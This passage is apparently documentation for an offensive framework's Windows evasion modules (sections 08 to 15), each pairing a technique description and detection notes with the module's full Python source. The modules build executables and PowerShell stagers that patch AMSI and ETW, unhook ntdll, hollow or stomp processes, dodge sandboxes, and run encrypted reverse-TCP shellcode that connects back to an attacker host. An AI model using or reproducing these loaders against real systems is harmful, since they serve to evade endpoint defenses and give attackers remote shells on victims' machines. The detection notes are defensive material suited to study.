**Detection notes.** Defenders detect this by comparing the in-memory `.text` of `amsi.dll` and `ntdll.dll` against their on-disk copies, watching for `VirtualProtect`/write access to those image pages from non-Microsoft modules, and looking for AMSI/ETW telemetry gaps around suspicious process activity. MITRE `T1562.001` (Impair Defenses: Disable or Modify Tools).

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
In-process ETW/AMSI patch evasion loader.

Patches AmsiScanBuffer and/or EtwEventWrite in-process, decrypts embedded
shellcode, and executes via CreateThread.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_c_backdoor, option_value
from lib.compile.etw_amsi_patch import EtwAmsiPatchBuilder


class Module(Backdoor):
    __info__ = {
        "name": "ETW/AMSI Patch Evasion",
        "description": (
            "Generate a Windows x64 EXE that patches AMSI (AmsiScanBuffer) and/or "
            "ETW (EtwEventWrite) in-process before decrypting and running shellcode."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://attack.mitre.org/techniques/T1562/001/",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    patch_amsi = OptBool(True, "Patch amsi.dll!AmsiScanBuffer", False)
    patch_etw = OptBool(True, "Patch ntdll.dll!EtwEventWrite", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(3000, "Sleep milliseconds after patching, before thread start", False)
    output_name = OptString("etw_amsi_patch.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        if not option_value(self, "patch_amsi") and not option_value(self, "patch_etw"):
            print_error("Enable at least one of patch_amsi or patch_etw.")
            return False

        builder = EtwAmsiPatchBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        ok = build_encrypted_c_backdoor(
            self,
            builder,
            build_source_kwargs={
                "patch_amsi": bool(option_value(self, "patch_amsi")),
                "patch_etw": bool(option_value(self, "patch_etw")),
            },
            output_name="etw_amsi_patch.exe",
            save_source_name="etw_amsi_patch.c",
        )
        if ok:
            print_info(
                f"AMSI patch: {option_value(self, 'patch_amsi')} | "
                f"ETW patch: {option_value(self, 'patch_etw')} | "
                f"Cipher: {option_value(self, 'cipher')}"
            )
        return ok
```

## 08 · Process Herpaderping Evasion

**File:** `herpaderping_evasion.py` — **Output:** `herpaderping.exe` (+ `herpaderping.c`)

**Technique.** Process Herpaderping (by jxy-s) is an evolution of Process Doppelgänging (`T1055.013`). The idea is to create a **mismatch between what is on disk and what is mapped into memory**:

1. Write the malicious payload into a temp file (`%TEMP%\ks_update.bin` by default).
2. Create a section object from that file and map it / create execution context from the mapped view.
3. Overwrite or replace the on-disk file with harmless, benign content **before** the process image is fully realized.
4. Execute from the already-mapped stale view.

On-access AV scans the on-disk file and sees a benign binary, while the process/loader runs the original mapped payload. Cleanup is also simpler because the file on disk never contains the final malicious image.

**How the module works.** `HerpaderpingBuilder` encrypts the payload and emits C implementing the map/decoy/execute sequence with the chosen `temp_filename`; `build_encrypted_c_backdoor` compiles it to `herpaderping.exe`. A `sleep` (default 5000 ms) delays execution.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `temp_filename`, `cipher`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Modern EDR filesystems use minifilter locking/scan-on-create, which blunts naive herpaderping. Residual telemetry: temp file created, handles to a section object, then the same file overwritten/truncated/replaced seconds later; process or thread creation tied to a file whose on-disk bytes don't match the mapped image; memory-mapped images not backed by a clean on-disk PE. References: `jxy-s/herpaderping`, MITRE `T1055`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Process Herpaderping-style evasion loader.

Writes shellcode to a temp file, creates a section mapping, overwrites the
on-disk file with a benign PE decoy, then executes from the mapped view.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_c_backdoor, option_value
from lib.compile.herpaderping import HerpaderpingBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Process Herpaderping Evasion",
        "description": (
            "Generate a Windows x64 EXE that maps shellcode via a file section, "
            "overwrites the on-disk file with decoy content (Herpaderping), "
            "and executes from the stale mapped view."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://attack.mitre.org/techniques/T1055/",
            "https://github.com/jxy-s/herpaderping",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    temp_filename = OptString("ks_update.bin", "Temp filename under %TEMP%", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(5000, "Sleep milliseconds before executing mapped shellcode", False)
    output_name = OptString("herpaderping.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        builder = HerpaderpingBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        ok = build_encrypted_c_backdoor(
            self,
            builder,
            build_source_kwargs={"temp_filename": str(option_value(self, "temp_filename") or "ks_update.bin")},
            output_name="herpaderping.exe",
            save_source_name="herpaderping.c",
        )
        if ok:
            print_info(
                f"Temp file: {option_value(self, 'temp_filename')} | "
                f"Cipher: {option_value(self, 'cipher')} | Sleep: {option_value(self, 'sleep')} ms"
            )
        return ok
```

## 09 · Module Stomping Evasion

**File:** `module_stomping_evasion.py` — **Output:** `module_stomping.exe` (+ `module_stomping.c`)

**Technique.** Module stomping hides shellcode in memory that appears to belong to a legitimate, signed DLL:

1. `LoadLibrary` a benign DLL — here `version.dll` by default (a Microsoft-signed system library that is rarely examined).
2. Locate a suitable section in its image (the `.text` code section).
3. Change page protections and overwrite that code with decrypted shellcode.
4. Execute from the stomped region.

Because the memory is part of a legitimately loaded module, memory scanners that whitelist images or check "is this address backed by a loaded DLL?" may overlook it.

**How the module works.** `ModuleStompingBuilder` builds the C source with the `dll_name` option; `build_encrypted_c_backdoor` emits and compiles `module_stomping.exe` (plus `module_stomping.c` when `save_source` is on). The payload is encrypted and optionally preceded by a sleep (default 5000 ms).

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `stomp_dll`, `cipher`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Compare in-memory section contents/hashes against the same module on disk, watch for write + `PAGE_EXECUTE_READ` transitions on image-backed pages, and detect threads whose start address is in a module's `.text` that has been modified. Loading `version.dll` for no reason before RWX activity is suspicious in combination. MITRE `T1055`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Module stomping evasion loader.

Loads a legitimate DLL locally, overwrites its .text section with decrypted
shellcode, and executes from the stomped region.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_c_backdoor, option_value
from lib.compile.module_stomping import ModuleStompingBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Module Stomping Evasion",
        "description": (
            "Generate a Windows x64 EXE that loads a benign DLL (default: version.dll), "
            "stomps its .text section with decrypted shellcode, and executes in-place."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://attack.mitre.org/techniques/T1055/",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    stomp_dll = OptString("version.dll", "DLL to load and stomp (.text section)", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(5000, "Sleep milliseconds before executing stomped code", False)
    output_name = OptString("module_stomping.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        builder = ModuleStompingBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        ok = build_encrypted_c_backdoor(
            self,
            builder,
            build_source_kwargs={"dll_name": str(option_value(self, "stomp_dll") or "version.dll")},
            output_name="module_stomping.exe",
            save_source_name="module_stomping.c",
        )
        if ok:
            print_info(
                f"Stomp DLL: {option_value(self, 'stomp_dll')} | "
                f"Cipher: {option_value(self, 'cipher')} | Sleep: {option_value(self, 'sleep')} ms"
            )
        return ok
```

## 10 · ntdll Unhooking Loader Evasion

**File:** `ntdll_unhooking_evasion.py` — **Output:** `ntdll_unhook.exe` (+ `ntdll_unhook.zig`)

**Technique.** Security products instrument user-mode APIs by patching the first bytes of `ntdll.dll` functions (jmp to their hook). A loader can undo this in its own process by **replacing the in-memory `.text` of ntdll with a clean copy loaded from disk** (or from `\KnownDlls\ntdll.dll`): map a fresh section of the file, copy its `.text` over the hooked copy, and restore protections. Subsequent native API calls go through clean stubs and the EDR's hooks never run.

**How the module works.** `NtdllUnhookingLoaderBuilder` emits a Zig implementation that performs the unhook first, then decrypts the embedded shellcode and executes it via `VirtualAlloc`/`CreateThread`. `build_encrypted_zig_backdoor` compiles it to `ntdll_unhook.exe`; `save_source` keeps `ntdll_unhook.zig`. Default sleep is 10000 ms, and both cipher choices are available.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `sleep` (default 10000), `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Monitor reads/opens of `ntdll.dll` after startup and writes to the module's code pages; compare in-memory vs disk bytes for `ntdll.dll` (the hook prologues suddenly match disk). Kernel/ETW events showing section mappings of ntdll are another lead. Reference: `Awesome-EDR-Evasion/Codes/06_ntdll_unhooking.c`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_zig_backdoor, option_value
from lib.compile.ntdll_unhooking_loader import NtdllUnhookingLoaderBuilder


class Module(Backdoor):
    __info__ = {
        "name": "ntdll Unhooking Loader Evasion",
        "description": (
            "Restore ntdll.dll .text from disk to strip userland hooks, then decrypt and "
            "run embedded shellcode via VirtualAlloc/CreateThread."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/JoasASantos/Awesome-EDR-Evasion/blob/main/Codes/06_ntdll_unhooking.c",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP", True)
    lport = OptPort(4444, "Connect-back port", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    cipher = OptChoice("chacha", "Shellcode encryption", True, ["chacha", "rc4"])
    sleep = OptInteger(10000, "Sleep ms before shellcode", False)
    output_name = OptString("ntdll_unhook.exe", "Output filename", False)
    optimization = OptChoice("ReleaseSmall", "Zig optimization", False, ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"])
    save_source = OptBool(False, "Save C source", False, advanced=True)
    windows_subsystem = OptChoice("windows", "PE subsystem", False, ["windows", "console"])

    def run(self):
        builder = NtdllUnhookingLoaderBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        return build_encrypted_zig_backdoor(
            self,
            builder,
            output_name="ntdll_unhook.exe",
            save_source_name="ntdll_unhook.zig",
        )
```

## 11 · PowerShell Stager Evasion

**File:** `powershell_stager_evasion.py` — **Output:** random `<name>_stager.ps1`

**Technique.** Generates a PowerShell backdoor `.ps1` with several layers of script-level evasion. Two modes exist:

- `reverse_shell` (default) — a built-in PowerShell/.NET TCP reverse shell to LHOST:LPORT; no embedded shellcode is needed.
- `shellcode_stager` — generates shellcode from `payload_path` and stages it in memory via `VirtualAlloc` + `CreateThread` (through PowerShell P/Invoke).

Evasion toggles:

- `bypass_amsi` (default true) — prepends an in-process AMSI bypass; `amsi_variant` selects which of the framework's bypass variants (`AMSI_VARIANTS`) to use.
- `bypass_scriptblock` — neuters ScriptBlockLogging (modifies the GPO cache in the registry and disables the PowerShell ETW provider) so the script's content is not logged in event 4104.
- `patch_etw` — patches `EtwEventWrite` in-process before the stager body.
- `gzip_encode` — wraps the final script in a gzip + base64 self-decoding one-liner, suitable for `powershell -EncodedCommand`.

**How the module works.** `build_powershell_stager` assembles the script from the options; the module writes it to a random or configured filename (always `.ps1`). If `shellcode_stager` mode is used, `generate_payload_bytes` first produces the payload and `report_payload_size` prints its size.

**Options.** `mode`, `lhost`, `lport`, `payload_path`, `encoder`, `bypass_amsi`, `amsi_variant`, `bypass_scriptblock`, `patch_etw`, `gzip_encode`, `output_name`.

**Detection notes.** PowerShell contains many native logging sources that fight back: ScriptBlockLogging (4104), ModuleLogging, Transcription, AMSI, and ETW. Detect `-EncodedCommand`/`-nop`/`-w hidden` command lines, gzip/base64 blobs, registry writes to ScriptBlockLogging policies, `powershell.exe` making outbound TCP connections or spawning `cmd.exe`/`powershell.exe`. AMSI bypasses are version-dependent and get signatured quickly. References: `tihanyin/PSSW100AVB`, Red Team Recipes (2025).

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
PowerShell stager with AMSI/ETW evasion prelude.

Generates a .ps1 script with optional in-process AMSI bypass, ETW patch,
gzip wrapper, and either a built-in reverse shell or shellcode stager mode.
"""

from kittysploit import *
from lib.c2.stager_evasion import AMSI_VARIANTS, DEFAULT_AMSI_VARIANT
from lib.compile.backdoor_helpers import generate_payload_bytes, option_value, report_payload_size
from lib.compile.powershell_stager import build_powershell_stager


class Module(Backdoor):
    __info__ = {
        "name": "PowerShell Stager Evasion",
        "description": (
            "Writes a PowerShell backdoor with optional AMSI bypass and ETW patch. "
            "Supports reverse-shell mode or shellcode stager mode (VirtualAlloc + CreateThread)."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "session_type": SessionType.SHELL,
        "listener": "listeners/multi/reverse_tcp",
        "references": [
            "https://github.com/tihanyin/PSSW100AVB",
            "https://redteamrecipes.com/blog/2025/11/Evasion/",
        ],
    }

    mode = OptChoice(
        "reverse_shell",
        "Stager mode",
        True,
        ["reverse_shell", "shellcode_stager"],
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address", True)
    lport = OptPort(4444, "Connect-back TCP port", True)
    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (shellcode_stager mode only)",
        False,
    )
    encoder = OptString("", "Encoder module path (shellcode_stager mode, optional)", False)
    bypass_amsi = OptBool(True, "Prepend AMSI bypass prelude", False)
    amsi_variant = OptChoice(
        DEFAULT_AMSI_VARIANT,
        "AMSI bypass variant when bypass_amsi is true",
        False,
        list(AMSI_VARIANTS.keys()),
    )
    bypass_scriptblock = OptBool(
        False,
        "Also neuter ScriptBlockLogging GPO cache + PS ETW provider",
        False,
    )
    patch_etw = OptBool(False, "Patch EtwEventWrite in-process before stager body", False)
    gzip_encode = OptBool(False, "Wrap final script in gzip+base64 one-liner", False)
    output_name = OptString("", "Output filename (.ps1); random if empty", False)

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        mode = str(option_value(self, "mode") or "reverse_shell").lower()
        shellcode = None
        if mode == "shellcode_stager":
            shellcode = generate_payload_bytes(self)
            if not shellcode:
                return False
            report_payload_size(shellcode)

        try:
            script = build_powershell_stager(
                lhost=str(option_value(self, "lhost") or "127.0.0.1"),
                lport=int(option_value(self, "lport") or 4444),
                bypass_amsi=bool(option_value(self, "bypass_amsi")),
                patch_etw=bool(option_value(self, "patch_etw")),
                amsi_variant=str(option_value(self, "amsi_variant") or DEFAULT_AMSI_VARIANT),
                bypass_scriptblock=bool(option_value(self, "bypass_scriptblock")),
                mode=mode,
                shellcode=shellcode,
                gzip_encode=bool(option_value(self, "gzip_encode")),
            )
        except Exception as exc:
            print_error(f"Failed to build PowerShell stager: {exc}")
            return False

        filename = str(option_value(self, "output_name") or "").strip()
        if not filename:
            filename = self.random_text(8) + "_stager.ps1"
        if not filename.lower().endswith(".ps1"):
            filename += ".ps1"

        self.write_out_dir(filename, script)
        print_success(f"Generated: {filename}")
        print_info(
            f"Mode: {mode} | AMSI: {option_value(self, 'bypass_amsi')} "
            f"({option_value(self, 'amsi_variant')}) | "
            f"ETW: {option_value(self, 'patch_etw')} | Gzip: {option_value(self, 'gzip_encode')}"
        )
        print_warning("Use only on authorized systems.")
        return True
```

## 12 · Process Hollowing Evasion

**File:** `process_hollowing_evasion.py` — **Output:** `process_hollowing.exe` (+ `process_hollowing.c`)

**Technique.** Classic process hollowing (`T1055.012`) gives the payload the identity of a legitimate process:

1. Create the host process suspended (default `notepad.exe`).
2. Unmap its original image from memory (`NtUnmapViewOfSection`).
3. Allocate a new region at the original image base and write the payload/PE into it.
4. Overwrite the thread context (`SetThreadContext`) so the entry point jumps to the payload.
5. Resume the thread — the process looks like `notepad.exe` on disk but runs attacker code.

**How the module works.** `ProcessHollowingBuilder` accepts the `target_path` host process; `build_encrypted_c_backdoor` encrypts the payload and compiles `process_hollowing.exe`. The optional sleep (default 10000 ms) occurs before resuming the thread, and `save_source` writes `process_hollowing.c`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `target_process`, `cipher`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Suspended process created, image base unmapped or replaced with a private allocation, main thread's entry point in memory not backed by the path's on-disk image, and a parent writing to a child's address space. ETW process events expose `ProcessStart` + section/image mismatches; memory scanning finds private executable pages at the original image base.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Process hollowing evasion loader.

Creates a suspended child process, unmaps its original image, maps encrypted
shellcode at the image base, hijacks the thread context, and resumes execution.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_c_backdoor, option_value
from lib.compile.process_hollowing import ProcessHollowingBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Process Hollowing Evasion",
        "description": (
            "Generate a Windows x64 EXE that hollows a suspended process (default: notepad.exe), "
            "replaces its memory with decrypted shellcode, and resumes the primary thread."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://attack.mitre.org/techniques/T1055/012/",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    target_process = OptString(
        r"C:\Windows\System32\notepad.exe",
        "Suspended host process path",
        False,
    )
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(10000, "Sleep milliseconds before resuming thread", False)
    output_name = OptString("process_hollowing.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        builder = ProcessHollowingBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        ok = build_encrypted_c_backdoor(
            self,
            builder,
            build_source_kwargs={"target_path": str(option_value(self, "target_process"))},
            output_name="process_hollowing.exe",
            save_source_name="process_hollowing.c",
        )
        if ok:
            print_info(
                f"Target: {option_value(self, 'target_process')} | "
                f"Cipher: {option_value(self, 'cipher')} | Sleep: {option_value(self, 'sleep')} ms"
            )
        return ok
```

## 13 · Sandbox Evasion Loader

**File:** `sandbox_evasion_loader_evasion.py` — **Output:** `sandbox_loader.exe` (+ `sandbox_loader.zig`)

**Technique.** Rather than decrypting and running shellcode unconditionally, the loader scores the environment first and aborts if it smells like a sandbox/VM. Typical heuristics in this family include:

- Low physical RAM, few CPU cores, small disk size.
- Missing or static mouse movement (sandbox VMs have no real user input).
- Sleep/timing acceleration checks — a sandbox that fast-forwards `Sleep()` produces a measurable time delta that gives it away.

The `min_sandbox_score` (1–5, default 2) sets how many heuristic hits trigger an abort. Only when the environment passes does the loader decrypt and execute the shellcode.

**How the module works.** `SandboxEvasionLoaderBuilder` takes the cipher, an optional extra sleep, and the minimum score; `build_encrypted_zig_backdoor` compiles the Zig loader to `sandbox_loader.exe`. Setting `save_source` keeps `sandbox_loader.zig`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `min_sandbox_score`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Sandbox designers counter this with realistic hardware specs, simulated mouse/keyboard input, and long detonation with interaction. On the host side, logging calls to `GetSystemInfo`, `GlobalMemoryStatusEx`, `GetCursorPos`, `QueryPerformanceCounter`/`GetTickCount` sequences in quick succession exposes the probe. MITRE `T1497` (Virtualization/Sandbox Evasion). Reference: `Awesome-EDR-Evasion/Codes/09_sandbox_evasion.c`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_zig_backdoor, option_value
from lib.compile.sandbox_evasion_loader import SandboxEvasionLoaderBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Sandbox Evasion Loader",
        "description": (
            "Apply sandbox heuristics (RAM/CPU/disk, mouse movement, sleep timing) and "
            "only execute decrypted shellcode when the environment looks benign."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/JoasASantos/Awesome-EDR-Evasion/blob/main/Codes/09_sandbox_evasion.c",
        ],
    }

    payload_path = OptString("payloads/stagers/windows/x86/reverse_tcp", "Payload path", True)
    lhost = OptString("127.0.0.1", "LHOST", True)
    lport = OptPort(4444, "LPORT", True)
    encoder = OptString("", "Encoder (optional)", False)
    cipher = OptChoice("chacha", "Cipher", True, ["chacha", "rc4"])
    min_sandbox_score = OptInteger(
        2,
        "Minimum heuristic hits before aborting (1-5)",
        False,
    )
    sleep = OptInteger(0, "Extra sleep ms before execution", False)
    output_name = OptString("sandbox_loader.exe", "Output filename", False)
    optimization = OptChoice("ReleaseSmall", "Optimization", False, ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"])
    save_source = OptBool(False, "Save C source", False, advanced=True)
    windows_subsystem = OptChoice("windows", "Subsystem", False, ["windows", "console"])

    def run(self):
        builder = SandboxEvasionLoaderBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
            min_score=int(option_value(self, "min_sandbox_score") or 2),
        )
        return build_encrypted_zig_backdoor(
            self,
            builder,
            output_name="sandbox_loader.exe",
            save_source_name="sandbox_loader.zig",
        )
```

## 14 · Sleep Obfuscation Evasion

**File:** `sleep_obfuscation_evasion.py` — **Output:** `sleep_obfuscation.exe` (+ `sleep_obfuscation.c`)

**Technique.** Implants spend most of their time sleeping between callbacks; memory scanners and EDRs exploit that window to dump and inspect mapped shellcode. Sleep obfuscation (popularized by Ekko and Foliage) makes the payload **invisible to memory scans while sleeping**:

- The shellcode region is encrypted in memory (XOR/RC4; here the builder takes a random 1-byte `obfuscation_key` generated with `secrets.token_bytes(1)`).
- Its pages are set to `PAGE_NOACCESS` (or `PAGE_READWRITE`) so scanners fault if they try to read.
- A waitable timer (`CreateTimerQueueTimer`) handles the wake-up; the timer callback/RtlCaptureContext-style flow decrypts the region, restores RX, and resumes execution.

**How the module works.** `SleepObfuscationBuilder` gets the payload cipher, sleep duration clamped to at least 1000 ms (default 15000 ms), and the random obfuscation key. `build_encrypted_c_backdoor` compiles the loader to `sleep_obfuscation.exe`; `save_source` writes `sleep_obfuscation.c`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `sleep` (minimum 1000 ms), `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Follow memory protection transitions: an executable region changing to `PAGE_NOACCESS`/`PAGE_READWRITE` and back to RX in a timed loop is highly characteristic. Timer-queue timers whose callbacks reference the encryption routine, and ROP/NtContinue-based wake-ups, are additional signals. Scanners increasingly use guard pages/ETW memory events or scan when pages are RX. References: `Cracked5pider/Ekko`, MITRE `T1497.003`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Sleep memory obfuscation evasion loader (Ekko/Foliage-style).

Encrypts the shellcode region in memory, sets pages to NOACCESS during a
waitable-timer sleep, restores RX, then executes.
"""

import secrets

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_c_backdoor, option_value
from lib.compile.sleep_obfuscation import SleepObfuscationBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Sleep Obfuscation Evasion",
        "description": (
            "Generate a Windows x64 EXE that obfuscates shellcode in memory during "
            "Sleep (XOR/RC4 + PAGE_NOACCESS, Ekko/Foliage-style) before execution."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://attack.mitre.org/techniques/T1497/003/",
            "https://github.com/Cracked5pider/Ekko",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    cipher = OptChoice("chacha", "Embedded payload encryption", True, ["chacha", "rc4"])
    sleep = OptInteger(
        15000,
        "Obfuscated sleep duration in milliseconds (minimum 1000)",
        False,
    )
    output_name = OptString("sleep_obfuscation.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        sleep_ms = max(1000, int(option_value(self, "sleep") or 15000))
        builder = SleepObfuscationBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=sleep_ms,
            obfuscation_key=secrets.token_bytes(1),
        )
        ok = build_encrypted_c_backdoor(
            self,
            builder,
            output_name="sleep_obfuscation.exe",
            save_source_name="sleep_obfuscation.c",
        )
        if ok:
            print_info(
                f"Obfuscated sleep: {sleep_ms} ms | "
                f"Payload cipher: {option_value(self, 'cipher')}"
            )
        return ok
```

## 15 · sRDI Reflective DLL Evasion

**File:** `srdi_evasion.py` — **Output:** `srdi_evasion.exe` (+ `srdi_loader.c`)

**Technique.** Reflective DLL injection loads a DLL from memory without `LoadLibrary`/`CreateRemoteThread`; the DLL carries its own loader. sRDI (monoxgas' "shellcode Reflective DLL Injection") adds a conversion step:

1. Wrap the raw shellcode in a **minimal PE DLL** exporting a function — here `Execute` by default (`build_shellcode_dll(raw_payload, export_name=...)`).
2. Convert that DLL into **position-independent shellcode** with `ConvertToShellcode`, using `HashFunctionName(export_name)` so the reflective loader finds the export by hash instead of a plaintext name string.
3. Encrypt the reflective shellcode and embed it in the loader EXE.

At runtime the embedded blob manually maps the DLL, resolves imports itself, and calls the export. Because the payload never depends on a remote loader or the normal Windows loader, it works in-process here.

**How the module works.** After the sRDI conversion, `SrdiLoaderBuilder` encrypts the result (ChaCha20/RC4) and generates the loader C; `compile_c_pe` builds `srdi_evasion.exe`. `save_source` writes `srdi_loader.c`. A `sleep` (default 10000 ms) and `windows_subsystem` are supported. References: `monoxgas/sRDI`, `stephenfewer/ReflectiveDLLInjection`.

